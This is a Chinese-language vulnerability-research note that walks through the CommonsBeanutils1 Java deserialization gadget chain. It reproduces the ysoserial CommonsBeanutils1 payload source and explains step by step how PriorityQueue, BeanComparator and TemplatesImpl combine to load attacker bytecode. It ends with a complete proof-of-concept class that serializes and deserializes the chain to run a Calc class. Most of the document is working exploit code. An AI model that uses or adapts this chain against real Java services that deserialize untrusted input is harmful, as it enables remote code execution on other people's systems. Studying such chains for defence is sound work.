---
title: "cb1"
slug: tk2wplf2dzc01m3c
doc_id: 263388983
category: "漏洞研究"
path: "漏洞研究 / 组件 / cb链"
created: 2026-03-29 03:50
updated: 2026-09-03 08:03
words: 7323
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/tk2wplf2dzc01m3c
---
建议自己跟着yso的链子走一遍调用流程

# 依赖
jdk8即可

```java
<dependency>  
 <groupId>commons-beanutils</groupId>  
 <artifactId>commons-beanutils</artifactId>  
 <version>1.9.2</version>  
</dependency>  
<!-- https://mvnrepository.com/artifact/commons-collections/commons-collections -->  
<dependency>  
 <groupId>commons-collections</groupId>  
 <artifactId>commons-collections</artifactId>  
 <version>3.1</version>  
</dependency>  
<!-- https://mvnrepository.com/artifact/commons-logging/commons-logging -->  
<dependency>  
 <groupId>commons-logging</groupId>  
 <artifactId>commons-logging</artifactId>  
 <version>1.2</version>  
</dependency>
```

**下载commons-beanutils源码**

```java
mvn dependency:sources -DincludeArtifactIds=commons-beanutils
```



# yso cb1利用链
```java
package ysoserial.payloads;

import java.math.BigInteger;
import java.util.PriorityQueue;

import org.apache.commons.beanutils.BeanComparator;

import ysoserial.payloads.annotation.Authors;
import ysoserial.payloads.annotation.Dependencies;
import ysoserial.payloads.util.Gadgets;
import ysoserial.payloads.util.PayloadRunner;
import ysoserial.payloads.util.Reflections;

@SuppressWarnings({ "rawtypes", "unchecked" })
@Dependencies({"commons-beanutils:commons-beanutils:1.9.2", "commons-collections:commons-collections:3.1", "commons-logging:commons-logging:1.2"})
@Authors({ Authors.FROHOFF })
public class CommonsBeanutils1 implements ObjectPayload<Object> {

	public Object getObject(final String command) throws Exception {
		final Object templates = Gadgets.createTemplatesImpl(command);
		// mock method name until armed
		final BeanComparator comparator = new BeanComparator("lowestSetBit");

		// create queue with numbers and basic comparator
		final PriorityQueue<Object> queue = new PriorityQueue<Object>(2, comparator);
		// stub data for replacement later
		queue.add(new BigInteger("1"));
		queue.add(new BigInteger("1"));

		// switch method called by comparator
		Reflections.setFieldValue(comparator, "property", "outputProperties");

		// switch contents of queue
		final Object[] queueArray = (Object[]) Reflections.getFieldValue(queue, "queue");
		queueArray[0] = templates;
		queueArray[1] = templates;

		return queue;
	}

	public static void main(final String[] args) throws Exception {
		PayloadRunner.run(CommonsBeanutils1.class, args);
	}
}
```

# commns BeanUtils简介
CommonsBeanUtils是一个操作JavaBean的工具类

JavaBean就是一个实体类的getter setter方法



我们可以通过CommonsBeanUtils中的静态方法PropertyUtils.getProperty来直接调用任意JavaBean的getter方法

**示例：**

**标准JavaBean类**

```java
package moon5.fun.deser.cb.cb1;

public class JavaBeanTest {
    private String name = "test";

    public String getName() {
        return name;
    }

    public void setName(String name) {
        this.name = name;
    }
}
```

**测试类**

```java
package moon5.fun.deser.cb.cb1;

import org.apache.commons.beanutils.*;

public class JavaBeanDemo {

    public static void main(String[] args) throws Exception {
        System.out.println(PropertyUtils.getProperty(new JavaBeanTest(),"name"));
    }

}
```

getProperty会自动找到name属性对应的getter方法，然后执行返回name属性的值。我们可以通过这种方式达到任意方法执行



# 利用链分析
## 链尾
链尾我们利用的是cc3中的利用方式，通过TemplatesImpl来动态加载类字节码

**TemplatesImpl调用链**

```java
TemplatesImpl.getOutputProperties() 
    -> TemplatesImpl.newTransformer()
        -> TemplatesImpl.getTransletInstance()
            -> TemplatesImpl.defineTransletClasses()
                -> TransletClassLoader.defineClass()
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774766346166-64dca94b-3b88-41cd-b6b9-c2fd1f2084e4.png)

可以发现调用链开头的getOutputProperties()方法是个getter方法，并且是public修饰的方法，我们可以通过getProperty去调用它

```java
public class Cb1Test {

    public static void main(String[] args) throws Exception {

        TemplatesImpl templates = new TemplatesImpl();
        setValue(templates, "_name", "test");
        setValue(templates, "_tfactory", new TransformerFactoryImpl());
        JavaClass calc = new ClassParser(Calc.class.getResourceAsStream("Calc.class"), "calc").parse();
        byte[][] byteCodes = {calc.getBytes()};
        setValue(templates, "_bytecodes", byteCodes);

        PropertyUtils.getProperty(templates, "outputProperties");

    }

    private static void setValue(Object obj, String fieldName, Object value) throws Exception {
        Class<?> clazz = obj.getClass();
        Field field = clazz.getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

}
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774766726863-ad09a96b-0f8a-44dd-acd9-17b647d7869d.png)

传入TemplatesImpl实例对象和属性名即可，属性名不需要带_，PropertyUtils会根据JavaBeans规范去寻找对应的getter方法

## 中间
我继续寻找有谁调用了getProperty方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774768210993-3bae4115-cac2-4f14-bf50-51eb3845bff5.png)

发现BeanComparator.compare方法调用了getProperty，compare这个方法我们很熟悉，很多调用链中都用到了这个方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774768286484-6d553409-f154-49f7-82f1-36bd361e7249.png)

继续寻找compare方法的调用

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774768431839-ac43239f-50c9-496f-acb2-e5fad98e5ee6.png)

发现一个眼熟的类，PriorityQueue.siftDownUsingComparator()方法调用了compare()，很明显这是cc2的调用链

接下来我们利用cc2来触发getProperty方法

```java
//        PropertyUtils.getProperty(templates, "outputProperties");

        BeanComparator<Object> beanComparator = new BeanComparator<>("outputProperties");
        PriorityQueue<Object> priorityQueue = new PriorityQueue<>(beanComparator);
        //设置queue数组中的第一个元素为无害元素，防止add时触发恶意执行
        priorityQueue.add("1");
        priorityQueue.add(templates);
        setValue(priorityQueue, "queue[1]", templates);

        Method heapify = priorityQueue.getClass().getDeclaredMethod("heapify");
        heapify.setAccessible(true);
        heapify.invoke(priorityQueue);
```

o1由**<font style="color:#080808;background-color:#ffffff;">comparator.compare((E) c, (E) queue[right]) > 0)</font>**<font style="color:#080808;background-color:#ffffff;">传入</font>

<font style="color:#080808;background-color:#ffffff;">property由实例化时赋值</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774769319585-7d5a8bf3-a60f-4d50-9fc4-90b35d7397ce.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774770443203-7fabcb1c-a8e9-4827-a70f-ead438a9db5a.png)

## 链首
链首的readObject和cc2也是一样，这里就不过多描述，直接放完整POC了

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774770536263-9a6b1e20-2f7b-49b3-9dc0-c6ad00707397.png)

```java
package moon5.fun.deser.cb.cb1;

import com.sun.org.apache.bcel.internal.classfile.ClassParser;
import com.sun.org.apache.bcel.internal.classfile.JavaClass;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import moon5.fun.Calc;
import org.apache.commons.beanutils.BeanComparator;
import org.apache.commons.beanutils.PropertyUtils;

import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.util.PriorityQueue;
import moon5.fun.ccTest;

public class Cb1Test {

    public static void main(String[] args) throws Exception {

        TemplatesImpl templates = new TemplatesImpl();
        setValue(templates, "_name", "test");
        setValue(templates, "_tfactory", new TransformerFactoryImpl());
        JavaClass calc = new ClassParser(Calc.class.getResourceAsStream("Calc.class"), "calc").parse();
        byte[][] byteCodes = {calc.getBytes()};
        setValue(templates, "_bytecodes", byteCodes);

//        PropertyUtils.getProperty(templates, "outputProperties");

        BeanComparator<Object> beanComparator = new BeanComparator<>("outputProperties");
        PriorityQueue<Object> priorityQueue = new PriorityQueue<>(beanComparator);
        //设置queue数组中的第一个元素为无害元素，防止add时触发恶意执行
        priorityQueue.add("1");
        priorityQueue.add(templates);
        setValue(priorityQueue, "queue[1]", templates);

        String payload = ccTest.serial(priorityQueue);
        ccTest.unserial(payload);

    }

    private static void setValue(Object obj, String fieldName, Object value) throws Exception {
        Class<?> clazz = obj.getClass();
        Field field = clazz.getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

}

```

# 流程分析
cb1链和cc2和cc3差不多，链尾利用的是cc3的链尾，通过TemplatesImpl动态加载类字节码来进行命令执行

中间通过BeanComparator.compare()方法来触发PropertyUtils.getProperty()去获取_outputProperties()对应的getter方法，进而触发链尾的逻辑

链首和cc2是一样的，从PriorityQueue.readObject()到<font style="color:#080808;background-color:#ffffff;">siftDownUsingComparator()会触发compare方法</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774790834635-e1d4ba2d-9955-4c97-87a1-ea300cbedd6b.png)
